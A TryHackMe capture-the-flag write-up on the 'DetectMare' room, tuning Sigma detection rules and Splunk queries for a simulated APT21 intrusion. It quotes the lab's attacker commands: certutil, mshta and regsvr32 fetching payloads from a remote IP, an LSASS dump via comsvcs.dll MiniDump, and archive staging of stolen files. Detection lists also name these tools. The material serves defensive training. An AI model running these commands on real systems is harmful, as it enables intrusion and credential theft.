# DetectMare Write-up

![Picture of the room](/Hard_rooms/DetectMare/Screenshots/00_Room.png)
> Link to the room: [DetectMare](https://tryhackme.com/room/detectmare)

Oh no, the Meridian Defense Research Institute just got hit with a **DetecMare**. APT21 supposedly went down their whole attack chain without a single detection fireing. Tom Becker, the lead detection engineer of THM Security Services (TSS) has given us the task to review their new detection rules

_Please read the whole case briefing on the static site of the first task in this room for more information_

## Tuning Detections

Our colleagues on the CSIRT collected the logs from the attack and ingested them into a splunk instance. That instance is connected to the TSS Detection-as-Code (DaC) application.

So first of all, let's read the `README.md` on the DaC application. It's basically a simple explanation of how their application works and what Detection-as-Code even is. I'd recommend this TryHackMe room for more reading:  [AI & Automation in Detection Engineering](https://tryhackme.com/room/aiautomationdetectioneng)

From the Readme, we know where the Threat intel write-up is. It's important to know about the Threat before we can actually write proper rules or in this case review their logic errors. From the threat intel research, we know which detections are open as pull requests and waiting for review

|#|Kill chain phase|Technique|PR|
|---|---|---|---|
|1|Initial Access|T1566.001: Spearphishing Attachment|PR #1|
|2|Execution|T1218: Signed Binary Proxy Execution|PR #2|
|3|Discovery|T1087 / T1018: Account & Remote System Discovery|*(no open PR)*|
|4|Credential Access|T1003.001: LSASS Memory|PR #3|
|5|Lateral Movement|T1550.002: Pass the Hash|PR #4|
|6|Exfiltration (staging)|T1560.001: Archive via Utility|PR #5|

### Initial Access

First of all, we should Identify the activity in the splunk instance. The threat intel gave us a valuable information: "_The lure was themed around a hypersonic test schedule, matching the national-security-themed social engineering APT21 is known for. On open, the **macro spawned a child process** that reached out to attacker infrastructure_"

We should know which file was opened by the infected user and watch for suspicious spawned processes like `cmd.exe`, `mshta.exe` or `regsvr32.exe` from that file. These are the observed commands executed by the macro

```
> cmd.exe /c certutil -urlcache -split -f http://45.77.12.9/u.dat %TEMP%\u.dat
> mshta.exe http://45.77.12.9/cfg.hta
> regsvr32.exe /s /n /u /i:http://45.77.12.9/s.sct scrobj.dll
```

Knowing it's an office document and macros triggered the commands, I wanted to see if an office file with macros (`.docm`) started any processes

Splunk query:
```txt
index="dac_lab" EventCode=1 "*.docm*"
| table _time EventCode CommandLine ParentCommandLine OriginalFileName User
```

![Detected_File](/Hard_rooms/DetectMare/Screenshots/01_Malicious-file.png)
> I forgot to include the user in this screenshot

We can now assume the `m.okafor` fell victim to a phishing mail.   
I started crafting my first rule. My first approach only got one detection instead of all five the pipeline checks for. My problem was that the detection only checked for processes spawned like `cmd.exe` or `powershell.exe`, `mshta.exe` or `regsvr32.exe`. I also forgot to include other office binaries as well like `OUTLOOK.EXE`

Learning from these mistakes, I crafted a detection that got 4/5 detections, yet one was still missing. Turns out my filter logic wasn't correct. In the `tss-dac / detections / environment-routines.md` file are two begin actives documented -> `officetelemetryagent.exe` spawned by any office application and `monthend_report.bat` which get's executed by Excel to spawn `cmd.exe`. Instead of checking if `monthend_report.bat` was in the CommandLine, I should've checked what this file even does

**Splunk Query**
```
index="dac_lab" Image="*cmd.exe" CommandLine="*monthend_report.bat*"
| table _time Image ParentImage CommandLine ParentCommandLine
```

![Macro spawns](/Hard_rooms/DetectMare/Screenshots/02_macro-spawned.png)

With that, I had all I need to complete the detection rule

```yaml
# Detection part
[...]
detection:
  selection_parent:
    ParentImage|endswith: 
      - '\WINWORD.EXE'
      - '\EXCEL.EXE'
      - '\OUTLOOK.EXE'
      - '\powershell.exe'
      - '\pwsh.exe'
      - 'POWERPNT.EXE'
  selection_child:
    Image|endswith:
      - '\cmd.exe'
      - '\powershell.exe'
      - '\certutil.exe'
      - '\curl.exe'
      - '\bitsadmin.exe'
      - '\mshta.exe'
      - '\regsvr32.exe'
      - '\rundll32.exe'
      - '\msiexec.exe'
      - '\msbuild.exe'
      - '\installutil.exe'
      - '\wscript.exe'
      - '\cscript.exe'
      - '\cmstp.exe'
      - '\hh.exe'
  filter_macro:
    ParentImage|endswith: '\EXCEL.EXE'
    Image|endswith: '\cmd.exe'
    ParentCommandLine|contains: 'C:\Finance\MonthEnd_Template.xlsm'
  filter_helper:
    Image|endswith: '\officetelemetryagent.exe'
  condition: (selection_parent and selection_child) and not (filter_macro or selection_parent and filter_helper)
[...]
```

### Execution

Next up, the attacker executes a proxy on the machine to bypass application control. 

Two commands were identified

```
> rundll32.exe C:\Users\m.okafor\AppData\Roaming\travel.dat,StartW
> regsvr32.exe /s C:\ProgramData\Intel\update.dat
```

I looked the activity up in splunk
```txt
index="dac_lab" EventID=1 Image="*rundll32.exe" OR Image="*regsvr32.exe"
| table _time User ParentImage Image CommandLine
```

Weirdly, I found another command which is a clear indicator of compromise

![Sigend Binary proxy](/Hard_rooms/DetectMare/Screenshots/03_Identified-proxy.png)

This command was already mentioned in the **Initial access phase**, so we should keep in mind that this can also be exploited

Before building the detection, we need to filter out two things to avoid false positives
- The software deployment tool `researchdeploy.exe` under `C:\ProgramData\ResearchIT\pkg\`
- A CAD license checker calling the `regsvr32` service against a license file in `AppData\Local\Temp`, identifiable by the `LicenseCheck` string. 

I first of all build the filter, since I kept getting false positives. Later I realized something crucial though. The false positives were caused because I checked the command line of two different events in one selection. I had the proxy command indicator (`\i:http`), the path indicator (Like `\ProgramData\`) and the file extensions (`.tmp` and `.dat`) all in one selection, yet the path indicators are in different commands than the proxy establishing

My final detection
```yaml
[...]
selection_parent:
    Image|endswith: 
      - '\rundll32.exe'
      - '\regsvr32.exe'
      - '\mshta.exe'
  selection_cmd:
    CommandLine|contains: 
      - '.sct'
      - '/i:http'
      - '/i:https'
  selection_path:
    CommandLine|contains: 
      - '\ProgramData\'
      - '\Users\Public\'
      - '\AppData\Local\Temp\'
      - '\AppData\Roaming\'
    CommandLine|contains: 
      - '.tmp'
      - '.dat'
  filter_research:
    ParentImage|endswith: '\researchdeploy.exe'
  filter_path: 
    CommandLine|contains: 'C:\ProgramData\ResearchIT\pkg\'
  filter_license:
    CommandLine|contains: 'LicenseCheck'
  condition: selection_parent and (selection_cmd or selection_path) and not (filter_research or filter_path or filter_license)
```

### Credential Access

The incident report mentions that the APT21 dumps LSASS with `rundll32.exe` and abuse the `comsvcs.dll`

The identified Command
```
> rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 660 C:\ProgramData\Intel\l.dmp full
```

Now before looking at the splunk interface, we should know which processes legitimately access LSASS. The `environment-routines.md` mentions
- `C:\Program Files\ResearchEDR\` sensors, and `WerFault.exe` crash dumps with access mask `0x1410`
- `C:\Program Files\ResearchPAM\` briefly opens LSASS as part of routine credential rotation checks

For LSASS dumping, we should investigate which processes access LSASS and then look for the suspicious ones

```txt
index="dac_lab" EventID=10 TargetImage="*lsass.exe*"
| stats count by SourceImage, GrantedAccess
```
> Sysmon EventID 10 logs events where one process accesses the other

![Accessed LSASS](/Hard_rooms/DetectMare/Screenshots/04_LSASS-access.png)

`edrsensor.exe`, `edrscan.exe`, `vaultagent.exe` and `WerFault.exe` are expected to access LSASS as mentioned by the `environment-routines.md` as well as their access mask. `taskmgr.exe` and `rundll32.exe` are the ones worth noting, but especially `rundll32.exe`

The access mask of `0x1fffff` stands for PROCESS_ALL_ACCESS, meaning it got access to the whole process. The Incident report also confirms APT21 using rundll32 for credential dumping. 

Now let's see if this is a minidump abusing `comsvcs.dll`
```txt
index="dac_lab" EventID=10 TargetImage="*\\lsass.exe*" SourceImage="C:\\Windows\\System32\\rundll32.exe"
| table _time, SourceImage, SourceUser, GrantedAccess, CallTrace
```
> CallTrace shows us it's indeed minidump based and not injection-based

![Accessed LSASS](/Hard_rooms/DetectMare/Screenshots/05_Minidump.png)

I started with the SourceImages and Calltraces first, common for Minidump-based LSASS dumping. I included SourceImages like `rundll32.exe` as well as Call traces like **`dbgcore.dll`**, **`dbghelp.dll`**, and **`comsvcs.dll`**. For the filter I went with one filter including all benign activities. I quickly realized that was a mistake since the rule got bypassed alot. The feedback was that I wasn't checking for access masks. So instead of checking for Call traces or image sources, I just relied on access masks used for LSASS dumping, but that quickly resulted in false positives. That's when I decided to rework my filters. The fix that worked was to do multiple filters instead of one checking the same access mask that was only needed for `werfault.exe`
 
```yaml
[...]
detection:
  selection_src:
    TargetImage|endswith: '\lsass.exe'
    GrantedAccess:
      - '0x1fffff'
      - '0x0010'
      - '0x1410'
      - '0x143a'
      - '0x1438'
      - '0x1010'
  filter_werfault:
    SourceImage|contains:
      - '\WerFault.exe'
    GrantedAccess:
      - '0x1410'
  filter_edr:
    SourceImage|startswith:
      - 'C:\Program Files\ResearchEDR\'
  filter_pam:
    SourceImage|startswith:
      - 'C:\Program Files\ResearchPAM\' 
  condition: selection_src and not (filter_edr or filter_werfault or filter_pam)
```

### Lateral Movement

Once the threat actor dumped hashes from the LSASS process, they proceed with a pass the hash attack in order to authenticate with the classified file servers. After that, they installed a remote service to execute payloads on the targets

```
> Logon: EventID 4624, LogonType 3, AuthenticationPackageName NTLM, KeyLength 0, ComputerName FS-CLASSIFIED01
> Service: EventID 7045, ServiceName WinHelpSvc, ServiceFileName C:\ProgramData\Intel\nt.dat, ComputerName FS-CLASSIFIED01
```

Let's investigate that on the splunk instance first. We are going to look for the pass the hash authentication
```txt
index=dac_lab EventID=4624 LogonType=3 KeyLength=0
| table _time AccountName LogonType KeyLength ComputerName
```

![PTH Login](/Hard_rooms/DetectMare/Screenshots/06_PTH.png)

Here we can see that the previously identified breached user `m.okafor` authenticated to the classified file server. We also see a different service called `svc_mes` authenticating with a key length of 0 since it still authenticates via NTLM

from the intel, we know that the Created service File name is `C:\ProgramData\Intel\nt.dat`, that's all we need to build the detection rule

```yaml
detection:
  selection_login:
    EventID: 4624
    LogonType: 3
    KeyLength: 0
    AuthenticationPackageName: NTLM
  selection_service:
    EventID: 7045
    ServiceFileName: 'C:\ProgramData\Intel\nt.dat'
  selection_pipes:
    EventID: 7045
    ServiceFileName|contains: 
      - 'cmd.exe'
      - 'powershell'
      - '-enc'
      - 'DownloadString'
  filter_MES:
    WorkstationName: 'MES-LEGACY01'
  filter_cluster:
    TargetUserName: 'svc_cluster'
    ComputerName:
      - 'FS-CLASSIFIED01.research.local'
      - 'FS-CLASSIFIED02.research.local'
  filter_backup:
    ServiceFileName|contains: 'C:\Program Files\ResearchIT\Patch\'
  condition: (selection_login or selection_service or selection_pipes) and not (filter_cluster or filter_MES or filter_backup)
```

I firstly created the login selection for suspicious logins that could indicate PtH authentication. Then I filtered out the `MES-LEGACY01` server since it also authenticates via NTLM, as well as the `svc_cluster` account logging in to the two classified servers.
After that I focused on the service creation selection. Only focusing on EventID `7045` would be too noisy and produce false positives, so I included an IoC of the threat actors. Yet I still had to exclude the backup service since its agent was running powershell commands. 

### Exfiltration (staging)

The attackers collected design and weapon files and compressed them into password protected archives

```
> rar a -hpP@ssw0rd! C:\Users\Public\d.rar \\fs-classified01\designs\*.sldprt
> 7z a -mx9 -pSecret C:\ProgramData\Intel\w.7z \\fs-classified02\weapons\*.catpart
> powershell.exe Compress-Archive -Path \\fs-classified01\designs\*.sldprt -DestinationPath C:\Users\Public\d.zip
```

Let's hunt for archiving activity in the splunk instance

```txt
index=dac_lab EventID=1 "*\\7z.exe" OR "*\\rar.exe*"
| table User, CommandLine ParentCommandLine ComputerName Image ParentImage
```

![Staging](/Hard_rooms/DetectMare/Screenshots/07_staging.png)

When you are running the query yourself, you'll notice a lot of other archiving activity that may look like staging, but this activity is documented as expected system activity. So take a look at the parent who spawned these `7z.exe` or `rar.exe` processes to filter it out, this will be crucial for the rule. Also, don't check for process created (`EventID: 1` combined with `Image|contains: [...].exe`) events in your detection rule, as an adversary might find a way to rename it. Because of that I missed some True positives, so I just removed it from my detection and only relied on the commands themselves

```yaml
detection:
  selection_cmd:
    CommandLine|contains:
      - 'powershell.exe'
      - '7z'
      - 'rar'
      - 'Compress-Archive'
      - 'Copy-Item'
      - 'DestinationPath'
  selection_extentions:
    CommandLine|contains:
      - '.catpart'
      - '.sldprt'
      - '.dwg'
      - '.zip'
  filter_patch:
    EventID: 7045
    ServiceFileName|contains: 'C:\Program Files\ResearchIT\Patch\'
  filter_backup:
    ParentImage: 'C:\Program Files\ResearchBackup\researchbackup.exe'
  filter_sw:
    CommandLine|contains: 'C:\ProgramData\SOLIDWORKS\SW_AutoBackup\'
    ParentImage: 'C:\Program Files\SOLIDWORKS\sldworks.exe'
  condition: selection_cmd and selection_extentions and not (filter_patch or filter_backup or filter_sw)
```

## Conclusion

A really challenging room, honestly. I've learned writing detection rules like 3 days ago, and doing this room was a big jump. I'm glad I got some practical experience now, even though it took me a long time figuring everything out. The DaC platform caught True positives and false positives. I would've appreciated more feedback there, so I could know what causes the false positives. Anyway, APT21 should now have a harder time breaking into Meridian Defense Research Institute, or any other adversaries copying their behavior 

Probably my last write-up for the year, so happy new year!
